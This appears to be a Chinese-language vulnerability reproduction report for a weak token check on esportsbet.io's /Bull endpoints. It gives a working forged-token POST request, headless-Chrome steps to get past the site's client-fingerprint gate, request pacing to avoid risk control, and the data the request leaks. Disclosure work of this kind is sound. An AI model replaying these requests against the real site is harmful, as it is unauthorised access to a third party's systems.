# esportsbet.io esbdjt/esb vhost /Bull/* 弱 Token 门（仅判非空）→ 伪造 Token 匿名读取赛事分析数据

同一漏洞在两个 vhost 均验证成立：
- **esbdjt.esportsbet.io**（finding_id=213，2026-11-05 本地）：GetTeamComparison 13250B / GetLiveStreaming 全量配置。
- **esb.esportsbet.io**（finding_id=215，2026-11-05 02:02–02:04 UTC）：GetTeamComparison 200 Success:true（正文 >6KB），TeamA=T1/Strength=1680/PlayerPrices(Peyz Price=7766010)/PlayerStrengths/MostPickHeroes。

**边界（esb vhost 实测）**：弱门是 /Bull 子应用特有——
- /api/GetMemberBalance 与 /api/GetMemberInfoV2：空 Token 和 rand44 伪 Token 均 200 {"StatusCode":-10,"StatusDesc":"Invalid Token"}（严格校验 Token 值，会员/资金数据不受影响）；
- /Bull/GetMemberBalance → HTTP 502 gocache（路由不存在，/Bull 无会员族路由）；
- 旁证：/Bull/GetCompanyInfo 伪 Token → 200 [{"Id":2958,"Name":"KZESSW",...}]，空 Token → -10（既有捕获 native_tfake.json）。

## 前置条件（两 vhost 通用）
1. 必须从目标 vhost 的页面上下文发起**同源**请求：edge 对裸 curl/requests 有客户端指纹门，直接打会拿到 406 或
   {"StatusCode":-98,"StatusDesc":"Only support encoding request"}。
   实测方式：headless Chrome 156 `--no-proxy-server` 加载入口页（esbdjt 用
   `https://esbdjt.esportsbet.io/esportsitev2/index.html?theme=esbio&parent=esportsbet.io&page=gamehall`，
   esb 用 `https://esb.esportsbet.io/esportsitev2/index.html`），等 document.readyState=complete（DOM 出现 APP_CONFIGURATION，
   location 变为 .../esportsitev2/index.html#/AuthenticationRequired），随后经 CDP Runtime.evaluate 在页面内同源 fetch。
2. 已知任意一个**真实赛事**三元组（数据由它驱动，假的返回 -94）：
   - ExtMatchId=57132（可从公开赛事页 __NEXT_DATA__ 的 predictions[].match_id 获取）
   - SportId=45（LOL）
   - SportEsmCode=lol

## 请求（页面内同源 fetch；esb vhost 实测包）
POST /Bull/GetTeamComparison HTTP/1.1
Host: esb.esportsbet.io
Content-Type: application/json; charset=UTF-8
X-Requested-With: XMLHttpRequest
cbv: 93600
msuv: 93600

{"Token":"l6ozWp4RmBPhRw3Sgy0ZAS8lmGvDOnM6PMEctWVaRKRJ","ExtMatchId":"57132","SportId":"45","SportEsmCode":"lol"}

Token 即任意 44 字符伪造值——校验只判非空，不验签。
（esbdjt vhost 实测仅 Content-Type + X-Requested-With 即可，cbv/msuv 非硬性。）

同一伪造 Token 在 esbdjt 亦可打直播流配置面：
POST /Bull/GetLiveStreaming
{"Token":"<同上伪造Token>","ExtMatchId":"57132","SportId":"45","SportEsmCode":"lol"}

## 成功判据（阳性）
HTTP 200 application/json（esbdjt 实测 13250B；esb 实测正文 >6KB 截断保存）：
{"Success":true,"ErrorCode":0,"Data":{...}}
- esbdjt Data keys = TeamA / TeamB / Confrontations；
- TeamA/TeamB 各含 Info + Strength + PlayerPrices + PlayerStrengths + MostPickHeroes + MostBanHeroesBlue/Red + SideStats + StatsLatest25 + MatchesLatest5（2×8 组）；
- Confrontations 为历史交手胜负统计；
- esb 回显示例：TeamA.Info={"Id":1,"Name":"T1"}、Strength=1680、WinRateLatest10=0.6、PlayerPrices=[{"TeamId":1,"PlayerId":7131,"PlayerName":"Peyz","Price":7766010,...}]；
GetLiveStreaming → {"Success":true,"ErrorCode":0,"Data":{"Desktop":{"Cn":{...},"En":{...},"Tw":{...}},"Mobile":{...}},"Date":"..."}。

## 阴性对照（必做，防误判）
1. Token="" + 真实三元组 → HTTP 200（52B）{"StatusCode":-10,"StatusDesc":"Invalid Token"}
   —— 证明接口并非完全无鉴权，空 Token 会被拒（排除「接口本就无鉴权」的误判）。
2. 伪造 Token + 三元组全 "1" → HTTP 200（58B）{"StatusCode":-94,"StatusDesc":"Response is nothing"}
   —— 证明数据返回确由真实赛事 ID 驱动，而非固定回显。
真/假分叉稳定：-10 / -94 / Success:true 三态可区分。

## 影响面判别（esb vhost 补充，必做）
- POST /api/GetMemberBalance（headers 同上，body {"Language":"eng","Token":"<rand44>"}，以及 Token=""）→ 均 200 {"StatusCode":-10,"StatusDesc":"Invalid Token"}：/api 会员族严格校验，弱门不波及资金数据；
- POST /Bull/GetMemberBalance → 502 gocache（路由不存在）：/Bull 无会员族路由，弱门无法触达资金数据。

## 敏感性边界
全量响应 grep：MemberCode=0、Balance=0、Statement=0、Url=0 —— 无会员/资金字段；Data 仅为赛事分析数据面（对阵/选手价格战力/英雄BP/历史交手/直播流配置/公司配置），故定级 medium。

## 失败时的常见原因
- 裸 curl/requests 直连 → 406 或 {"StatusCode":-98,"StatusDesc":"Only support encoding request"}：edge 客户端指纹门，必须走真实浏览器页面同源上下文。
- {"StatusCode":-10,"StatusDesc":"Invalid Token"} → Token 为空；换任意非空串即可。
- {"StatusCode":-94,"StatusDesc":"Response is nothing"} → 三元组（ExtMatchId/SportId/SportEsmCode）与真实赛事不匹配；从公开赛事页 __NEXT_DATA__ predictions[].match_id 取当前真实赛事换上。
- 请求经代理导致指纹变化 → 用 --no-proxy-server 直连。

## 复测命令骨架（CDP）
python3 cdp_capture.py "ws://127.0.0.1:<port>/devtools/page/<id>" "https://<vhost>.esportsbet.io/esportsitev2/index.html[?theme=esbio&parent=esportsbet.io&page=gamehall]" 25
先加载页面取同源 origin，再页内 fetch POST；请求间隔 ≥4.5s 防风控。

## provenance
- esbdjt：2026-11-05（本地）headless Chrome 156 CDP 127.0.0.1:19443 --no-proxy-server，页面内同源 fetch，间隔 4.5s；产物 replay_main.json / capture_full.json / teamcomparison_full.json。
- esb：2026-11-05 02:02–02:04 UTC，本机 headless Chrome 156 (CDP 127.0.0.1:19445) --no-proxy-server 直连 esb 443，页内同源 fetch；产物 probe_esb_gate.json（BULL-team 正文 6000B 截断保存）、probe_bull_balance.json。